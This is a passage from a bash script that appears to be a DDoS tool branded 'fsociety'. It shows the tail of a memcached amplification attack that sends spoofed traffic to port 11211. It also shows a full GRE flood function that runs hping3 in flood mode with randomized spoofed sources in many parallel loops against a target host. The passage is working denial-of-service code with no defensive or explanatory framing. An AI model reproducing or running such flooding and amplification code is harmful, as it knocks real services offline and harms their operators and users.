                echo -e "[$(date '+%H:%M:%S')] MEMCACHED AMP — Spoofed ${host} → ${memc_ip}:11211" >> "$log"
                exec 3>&- 2>/dev/null
            }
            sleep 0.0$(($RANDOM % 3 + 1))
        done
        ) &
    done
    echo -e "${GREEN}[✓] MEMCACHED AMP — ${threads} amplification${NC}"
    echo -e "${YELLOW}    Log: tail -f $log${NC}"
    wait
}

# ─── L3: GRE FLOOD ─────────────────────────────────────────
_run_gre_flood() {
    local host="$1" port="$2" threads="$3"
    local log="/tmp/fsociety_ddos_gre.log"
    install_if_missing "hping3" 2>/dev/null
    > "$log"
    echo -e "${GREEN}[✓] GRE FLOOD — ${host}:${port} — ${threads} thread${NC}" > "$log"
    for ((i=0; i<threads; i++)); do
        (
        while true; do
            sudo hping3 -H "$host" -p "$port" --flood -q --rand-source 2>/dev/null &
            sleep $((RANDOM % 8 + 3))
            kill $! 2>/dev/null
            local now=$(date '+%H:%M:%S')
            echo -e "[${now}] GRE — Tunnel flood ${host}:${port}" >> "$log"
        done
        ) &
    done
    echo -e "${GREEN}[✓] GRE FLOOD — ${threads} GRE tunnel flood${NC}"
    echo -e "${YELLOW}    Log: tail -f $log${NC}"
    wait
}
